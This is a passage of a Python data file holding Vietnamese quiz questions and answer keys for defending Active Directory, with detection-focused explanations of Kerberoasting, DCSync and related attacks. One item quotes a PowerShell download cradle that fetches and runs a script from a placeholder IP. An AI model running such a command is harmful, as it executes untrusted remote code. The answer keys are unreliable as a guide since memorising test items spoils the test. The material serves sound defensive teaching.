         'Sự kiện `4104` được ghi lại trên máy trạm của nhân viên kế toán. Đánh giá nào đúng nhất?\n\n```\nEventID 4104  Microsoft-Windows-PowerShell/Operational\nScriptBlock text:\n  $c = New-Object Net.WebClient\n  IEX $c.DownloadString("http://203.0.113.9/a.ps1")\n```',
         ['Tải và chạy mã từ máy ngoài vào bộ nhớ; cô lập máy, chặn địa chỉ',
          'Lệnh quản trị thông thường; chỉ cần ghi nhận',
          'Windows Update tự động của PowerShell; không cần xử lý',
          'Lỗi cấu hình Group Policy; chạy `gpupdate /force`'],
         0,
         {'ok': 'Mẫu `IEX (DownloadString ...)` là kiểu "download cradle": tải mã từ xa và thực thi thẳng trong bộ nhớ, không để lại tệp. Với máy kế toán không có lý do quản trị, cần cô lập, chặn `203.0.113.9`, xem tiến trình cha (ví dụ Office hay trình duyệt) và quét thêm các máy khác.',
          'B': 'Cập nhật phần mềm hợp pháp thường qua kênh chính thức có chữ ký chứ không `IEX` mã tải từ IP trần. Việc người dùng kế toán chạy lệnh như vậy là bất thường.',
          'C': 'Windows Update không dùng `DownloadString` và `IEX` trong PowerShell của người dùng. Cách giải thích này không đúng cơ chế.',
          'D': 'GPO không tải mã thực thi từ một IP công cộng bằng script block của người dùng. `gpupdate` không liên quan tới hành vi tải và chạy mã.'}),
    ]),
    ('Mục 6 – Kerberoasting và AS-REP Roasting', [
        ('M3 · Điều kiện Kerberoasting · Nhận biết',
         'Điều kiện cần để một tài khoản có thể bị **Kerberoasting** (MITRE T1558.003)?',
         ['Tài khoản người dùng có SPN',
          'Tài khoản bật cờ `DONT_REQ_PREAUTH`',
          'Tài khoản có quyền DS-Replication-Get-Changes-All',
          'Tài khoản máy chạy hệ điều hành cũ'],
         0,
         {'ok': 'Kerberoasting cần tài khoản có SPN (nhất là tài khoản người dùng, vì mật khẩu do con người đặt) và kẻ tấn công xin được service ticket mã hoá bằng khoá của tài khoản đó rồi bẻ offline. Chỉ cần một tài khoản domain thường là đủ để xin vé.',
          'B': 'Cờ `DONT_REQ_PREAUTH` là điều kiện của AS-REP Roasting (T1558.004), tấn công khác nhắm vào bước AS-REQ chứ không phải vé dịch vụ.',
          'C': 'Quyền replication là điều kiện của DCSync (T1003.006), dùng để sao chép dữ liệu AD và không liên quan tới việc xin vé dịch vụ.',
          'D': 'Chữ ký SMB bị tắt dẫn tới rủi ro relay NTLM, một nhóm tấn công khác. Nó không phải điều kiện của Kerberoasting.'}),
        ('M3 · Điều kiện AS-REP Roasting · Nhận biết',
         'Giá trị thuộc tính nào của tài khoản khiến nó bị **AS-REP Roasting** (T1558.004)?',
         ['Cờ `DONT_REQ_PREAUTH`',
          'Cờ `PASSWD_NOTREQD`',
          'Cờ `TRUSTED_FOR_DELEGATION`',
          'Cờ `ACCOUNTDISABLE`'],
         0,
         {'ok': 'Khi tắt pre-auth, KDC trả AS-REP cho bất kỳ ai gửi AS-REQ có tên tài khoản, kèm dữ liệu mã hoá bằng khoá của user. Kẻ tấn công không cần mật khẩu nào, chỉ cần tên, rồi bẻ offline. Phát hiện bằng `Get-ADUser -Filter "DoesNotRequirePreAuth -eq $true"`.',
          'B': '`PASSWD_NOTREQD` cho phép mật khẩu rỗng, là lỗi cấu hình khác. Nó không làm KDC bỏ qua pre-auth.',
          'C': '`TRUSTED_FOR_DELEGATION` liên quan uỷ quyền (unconstrained delegation), một rủi ro riêng cần thu hẹp, và không phải điều kiện của AS-REP Roasting.',
          'D': 'Tài khoản bị vô hiệu hoá không xin được vé nên không bị roasting. Cờ này không liên quan tới pre-authentication.'}),
        ('M3 · Dấu hiệu RC4 · Thông hiểu',
         'Vì sao sự kiện `4769` với **Ticket Encryption Type `0x17`** là dấu hiệu đáng chú ý khi săn Kerberoasting?',
         ['Công cụ thường hạ vé xuống RC4 thay vì AES',
          'RC4 là kiểu mã hoá duy nhất xin được vé dịch vụ',
          'Vé đã được giải mã thành công trên DC',
          'Đồng hồ client lệch hơn 5 phút so với DC'],
         0,
         {'ok': 'RC4-HMAC (`0x17`) dùng khoá là băm NTLM không muối nên bẻ nhanh hơn nhiều so với AES (`0x12` AES256, `0x11` AES128). Đa số client hiện đại dùng AES, vì vậy nhiều `4769` mã hoá RC4 dồn dập từ một nguồn là dấu hiệu Kerberoasting; cần loại trừ ứng dụng cũ hợp lệ.',
          'B': 'RC4 không phải kiểu bắt buộc. Windows hiện đại hỗ trợ và ưu tiên AES, nên RC4 là ngoại lệ chứ không phải đường duy nhất.',
          'C': 'KDC không giải mã vé dịch vụ để lộ mật khẩu; vé được mã hoá bằng khoá của dịch vụ. Kẻ tấn công bẻ offline sau khi lấy vé, nên log chỉ cho biết vé đã được cấp.',
          'D': 'Lệch giờ sinh lỗi `KRB_AP_ERR_SKEW`, không đổi trường kiểu mã hoá. Giá trị `0x17` chỉ nói về thuật toán dùng mã hoá vé.'}),
        ('M3 · gMSA chống roasting · Thông hiểu',
         'Vì sao chuyển tài khoản dịch vụ sang **gMSA** giảm mạnh rủi ro Kerberoasting?',
         ['Mật khẩu 240 ký tự ngẫu nhiên, AD tự xoay định kỳ',
          'gMSA tắt hoàn toàn Kerberos cho dịch vụ',
          'gMSA lưu mật khẩu trong tệp trên máy chủ ứng dụng',
          'gMSA chuyển dịch vụ sang NTLM v2'],
         0,
         {'ok': 'gMSA có mật khẩu 240 ký tự do AD sinh và tự đổi (mặc định 30 ngày), máy chủ được phép lấy qua `PrincipalsAllowedToRetrieveManagedPassword`. Kẻ tấn công vẫn xin được vé nhưng không bẻ nổi mật khẩu ngẫu nhiên dài như vậy.',
          'B': 'gMSA vẫn dùng Kerberos và dịch vụ vẫn có SPN, nên vé vẫn được cấp. Mục tiêu là làm vé vô dụng vì mật khẩu quá mạnh.',
          'C': 'Mật khẩu không nằm trong tệp trên máy chủ; AD quản lý và cấp cho các máy được phép khi cần. Người quản trị không phải nhớ hay nhập mật khẩu.',
          'D': 'gMSA không hạ xuống NTLM. Dùng NTLM làm yếu bảo mật và mở ra Pass-the-Hash, đi ngược mục tiêu cứng hoá.'}),
        ('M3 · Honeypot SPN · Vận dụng',
         'Muốn **phát hiện sớm** Kerberoasting bằng tài khoản mồi (honeypot SPN). Cấu hình nào hợp lý?',
         ['Tạo tài khoản có SPN hấp dẫn, mật khẩu rất dài; cảnh báo mọi `4769` tới nó',
          'Tạo tài khoản có SPN, mật khẩu `Summer2026!`; cảnh báo khi đăng nhập',
          'Tắt audit Kerberos Service Ticket Operations',
          'Thêm SPN mồi vào `krbtgt`, giám sát đổi mật khẩu'],
         0,
         {'ok': 'Honeypot SPN là tài khoản thật nhưng không dịch vụ nào dùng; vì thế bất kỳ `4769` nào tới nó đều đáng ngờ. Mật khẩu rất dài khiến vé vô dụng nếu bị bẻ, và nhớ bật Audit Kerberos Service Ticket Operations để có `4769`.',
          'B': 'Mật khẩu yếu cho tài khoản có quyền hay thấy trong AD là rủi ro thật nếu bị bẻ, và không cần mật khẩu yếu để cảnh báo. Việc phát hiện dựa trên yêu cầu vé, không phải khi đăng nhập.',
          'C': 'Tắt audit làm mất nguồn dữ liệu `4769` nên không phát hiện được Kerberoasting. Muốn giảm nhiễu phải lọc, không phải tắt.',
          'D': 'Không nên đổi SPN của `krbtgt`, và tài khoản này không phải mồi phù hợp. Kerberoasting nhắm tài khoản người dùng có SPN, nên mồi phải đúng loại.'}),
        ('M3 · Phân tích 4769 · Phân tích',
         'Trên DC thu được các sự kiện `4769` (tóm tắt). Kết luận và hành động đầu tiên?\n\n```\n14:02:10 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-sql   Enc=0x17\n14:02:10 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-web   Enc=0x17\n14:02:11 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-backup Enc=0x17\n14:02:11 4769 Client=tom@EXAMPLE.COM Addr=192.0.2.45 Service=svc-iis   Enc=0x17\n14:05:30 4769 Client=an@EXAMPLE.COM  Addr=192.0.2.60 Service=cifs/fs01 Enc=0x12\n```',
         ['Kerberoasting; cô lập máy, đổi mật khẩu tài khoản dịch vụ',
          'Hoạt động bình thường; bỏ qua vì kiểu mã hoá không quan trọng',
          'AS-REP Roasting; bật pre-auth cho tài khoản `tom`',
          'Golden Ticket; đổi mật khẩu `krbtgt` hai lần ngay lập tức'],
         0,
         {'ok': 'Một client xin nhiều vé của các tài khoản dịch vụ khác nhau chỉ trong 2 giây và đều bằng RC4 `0x17`, trong khi truy cập thông thường dùng AES `0x12`, là dấu hiệu Kerberoasting điển hình. Hành động: cô lập máy `192.0.2.45`, đặt lại mật khẩu dịch vụ dài, chuyển gMSA và bật AES.',
          'B': 'Người dùng thường chỉ xin vé cho dịch vụ mình dùng, không quét hàng loạt tài khoản `svc-*` bằng RC4 trong thời gian ngắn. Kiểu mã hoá ở đây chính là manh mối.',
          'C': 'AS-REP Roasting để lại `4768` với Pre-Authentication Type 0, không phải `4769`. Các sự kiện ở đây là yêu cầu service ticket.',
          'D': 'Golden Ticket nhắm TGT giả mạo, thường không có chuỗi `4768/4769` bình thường trước đó. Dữ liệu ở đây là xin vé dịch vụ thật, chưa đủ để đổi krbtgt.'}),
    ]),
    ('Mục 7 – Các tấn công định danh khác và phòng thủ', [
        ('M3 · Điều kiện DCSync · Nhận biết',
         'Tài khoản cần có quyền nào trên đối tượng domain để thực hiện **DCSync** (T1003.006)?',
         ['`DS-Replication-Get-Changes` và `DS-Replication-Get-Changes-All` trên gốc domain',
          '`SeDebugPrivilege` và `SeLoadDriverPrivilege` trên máy trạm của kẻ tấn công',
          '`Write` trên thuộc tính `servicePrincipalName` của tài khoản dịch vụ trong domain',
          '`Replicate Directory Changes` chỉ trên OU chứa tài khoản người dùng'],
         0,
         {'ok': 'DCSync giả làm DC gọi giao thức sao chép thư mục (DRSUAPI) để xin băm mật khẩu. Nó cần các quyền mở rộng DS-Replication-Get-Changes và Get-Changes-All ở đối tượng gốc domain; mặc định chỉ DC, Domain Admins, Enterprise Admins có. Quyền này cấp cho tài khoản thường là dấu hiệu backdoor.',
          'B': '`SeDebugPrivilege` và `SeLoadDriverPrivilege` là đặc quyền hệ điều hành cục bộ, dùng để đọc bộ nhớ tiến trình hoặc nạp driver. Chúng không cấp quyền sao chép AD.',
          'C': 'Ghi vào `servicePrincipalName` cho phép gán SPN để chuẩn bị Kerberoasting có chủ đích. Nó không cho phép lấy băm bằng sao chép.',
          'D': 'Quyền replication phải nằm trên đối tượng gốc của domain (naming context), không chỉ ở một OU. Quyền ở OU không đủ để sao chép toàn bộ dữ liệu mật khẩu.'}),
        ('M3 · Credential Guard · Nhận biết',
         '**Credential Guard** giúp bảo vệ trước tấn công nào?',
         ['Đọc băm NTLM và TGT từ LSASS',
          'Kerberoasting nhắm vào tài khoản dịch vụ',
          'Password spraying qua dịch vụ RDP',
          'DCSync từ máy không phải DC'],
         0,
         {'ok': 'Credential Guard dùng virtualization-based security để lưu bí mật đăng nhập (băm NTLM, TGT) trong tiến trình tách biệt, nên công cụ đọc bộ nhớ LSASS thông thường không lấy được. Nó làm khó Pass-the-Hash/Pass-the-Ticket từ máy bị chiếm.',
          'B': 'Kerberoasting xảy ra ở bước xin vé dịch vụ trên DC và bẻ khoá offline, độc lập với bộ nhớ máy trạm. Credential Guard không thay đổi mã hoá vé dịch vụ.',
          'C': 'Credential Guard không khoá địa chỉ IP hay chống dò mật khẩu. Password spraying cần MFA, danh sách mật khẩu cấm và giám sát.',
          'D': 'Quyền sao chép thư mục do ACL của domain quy định, không do Credential Guard. Cần rà soát ACL và giám sát `4662` để phát hiện DCSync.'}),
        ('M3 · Golden và Silver Ticket · Thông hiểu',
         'Điểm khác biệt chính giữa **Golden Ticket** và **Silver Ticket**?',
         ['Golden giả TGT bằng băm `krbtgt`; Silver giả service ticket bằng băm dịch vụ',
          'Golden giả service ticket bằng băm dịch vụ; Silver giả TGT bằng băm `krbtgt`',
          'Golden cần quyền Domain Admin; Silver chỉ cần quyền người dùng thường',
          'Golden chỉ chạy trên Windows Server; Silver trên Windows 11'],
         0,
         {'ok': 'Golden Ticket (T1558.001) là TGT giả có được nhờ băm krbtgt, cho phép xin vé mọi dịch vụ. Silver Ticket (T1558.002) là service ticket giả chỉ cần băm tài khoản dịch vụ, giới hạn một dịch vụ và không liên hệ KDC nên DC không ghi `4769`.',
          'B': 'Phương án đảo vai trò: băm krbtgt là của Golden, còn băm tài khoản dịch vụ là của Silver. Đảo như vậy làm hiểu sai phạm vi tấn công.',
          'C': 'Cả hai đều cần có bí mật tương ứng (băm krbtgt hoặc băm tài khoản dịch vụ); người dùng thường không tự làm được. Quyền Domain Admin không phải điều kiện cần cho Silver.',
          'D': 'Hai kỹ thuật không gắn với hệ điều hành cụ thể. Chúng khai thác cơ chế Kerberos của domain nên hoạt động trên bất kỳ máy nào trong domain.'}),
        ('M3 · Đổi mật khẩu krbtgt · Thông hiểu',
         'Sau khi nghi ngờ **Golden Ticket**, tại sao phải đặt lại mật khẩu `krbtgt` **hai lần**?',
         ['Domain giữ mật khẩu hiện tại và trước đó',
          'Lần đầu đổi mật khẩu TGT, lần hai đổi mật khẩu service ticket',
          'Lần đầu áp cho DC chính, lần hai áp cho RODC',
          'Mỗi lần đổi chỉ có hiệu lực 12 giờ'],
         0,
         {'ok': 'AD lưu hai khoá krbtgt: hiện tại và trước đó, để vé cũ còn xác thực được. Đổi một lần thì khoá bị lộ vẫn là khoá trước đó nên còn dùng được; đổi lần hai (sau khi sao chép và chờ hết hạn TGT, thường vài giờ) mới loại bỏ.',
          'B': 'Service ticket mã hoá bằng khoá tài khoản dịch vụ, không do krbtgt. Việc đổi krbtgt hai lần không đổi mật khẩu các dịch vụ.',
          'C': 'RODC có tài khoản krbtgt riêng; thao tác không chia theo từng loại DC như vậy. Lý do hai lần nằm ở cơ chế giữ khoá trước đó.',
          'D': 'Thay đổi mật khẩu có hiệu lực cho tới khi đổi tiếp, không tự hết hạn sau 12 giờ. Khoảng chờ giữa hai lần là để sao chép và vé cũ hết hạn.'}),
        ('M3 · Chống password spraying · Vận dụng',
         'Thấy nhiều `4625`/`4771` trên nhiều tài khoản khác nhau từ cùng nguồn, mỗi tài khoản chỉ 1–2 lần nhập sai. Biện pháp nào hiệu quả nhất?',
         ['MFA, mật khẩu bị cấm, cảnh báo một nguồn sai nhiều tài khoản',
          'Hạ ngưỡng khoá tài khoản xuống 1 lần sai liên tiếp',
          'Tăng thời gian sống của TGT lên mức tối đa',
          'Tắt audit đăng nhập thất bại để giảm nhật ký'],
         0,
         {'ok': 'Password spraying (T1110.003) thử một mật khẩu phổ biến trên nhiều tài khoản để tránh khoá, nên cần chặn mật khẩu yếu, bắt MFA và phát hiện theo nguồn: nhiều tài khoản sai từ một địa chỉ trong thời gian ngắn. Có thể kết hợp chặn IP hoặc smart lockout.',
          'B': 'Spraying chính là tránh ngưỡng khoá bằng cách mỗi tài khoản chỉ thử vài lần. Hạ ngưỡng xuống 1 lần còn gây khoá tài khoản hàng loạt (từ chối dịch vụ) mà không ngăn kẻ tấn công.',
          'C': 'Tăng thời gian sống TGT làm vé bị đánh cắp có giá trị lâu hơn, và không cản việc dò mật khẩu. Đây là thay đổi ngược hướng cứng hoá.',
          'D': 'Tắt audit lỗi làm mất dữ liệu phát hiện. Các `4625`/`4771` chính là bằng chứng của spraying nên cần giữ và phân tích.'}),
        ('M3 · Phát hiện DCSync · Phân tích',
         'Trên DC có sự kiện `4662` dưới đây. Kết luận và hành động?\n\n```\n4662  Subject: EXAMPLE\\svc-backup  (máy 192.0.2.77, không phải DC)\n      Object Type: domainDNS\n      Properties : {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}\n      Access Mask: 0x100  (Control Access)\n```',
         ['Nghi DCSync; cô lập máy, thu hồi quyền, đổi `krbtgt` hai lần',
          'Sao lưu theo lịch; ghi vào nhật ký rồi bỏ qua',
          'Kerberoasting; chuyển `svc-backup` sang gMSA',
          'Lỗi sao chép giữa hai DC; chạy `repadmin /syncall`'],
         0,
         {'ok': 'GUID `1131f6ad-...` là quyền DS-Replication-Get-Changes-All trên đối tượng domain. Khi chủ thể là tài khoản người dùng/dịch vụ từ máy không phải DC, đó là dấu hiệu DCSync. Cần cô lập, kiểm tra ACL domain, thu hồi quyền replication, đổi mật khẩu tài khoản có thể bị lộ và đặt lại krbtgt hai lần.',
          'B': 'Sao lưu AD hợp lệ thường dùng tài khoản/phương thức khác và chạy trên máy chủ sao lưu đã biết. Một tài khoản dịch vụ đọc quyền replication từ máy lạ không thể bỏ qua.',
          'C': 'Kerberoasting để lại `4769` mã hoá RC4 ở DC chứ không phải `4662` với quyền replication trên domainDNS. Phân loại sai sẽ dẫn tới đáp ứng sai.',
          'D': 'Sao chép giữa các DC do tài khoản máy của DC thực hiện, không phải một tài khoản dịch vụ trên máy trạm. `repadmin /syncall` không giải thích chủ thể lạ.'}),
    ]),
]


def build():
    return jd_lib.assemble(
        'vcsm3', 'Ôn M3', 'Ôn Module 3 – Windows Server & Active Directory Security',
        'Phạm vi: triển khai AD DS, phân tích xác thực Kerberos, cấu hình Group Policy, Event Viewer, PowerShell và phòng chống tấn công Kerberoasting/AS-REP Roasting để quản trị và bảo vệ hệ thống định danh tập trung.',
        PARTS, theory=THEORY,
        intro_head='Bối cảnh: **Ôn theo khoá học – Module 3**. ')
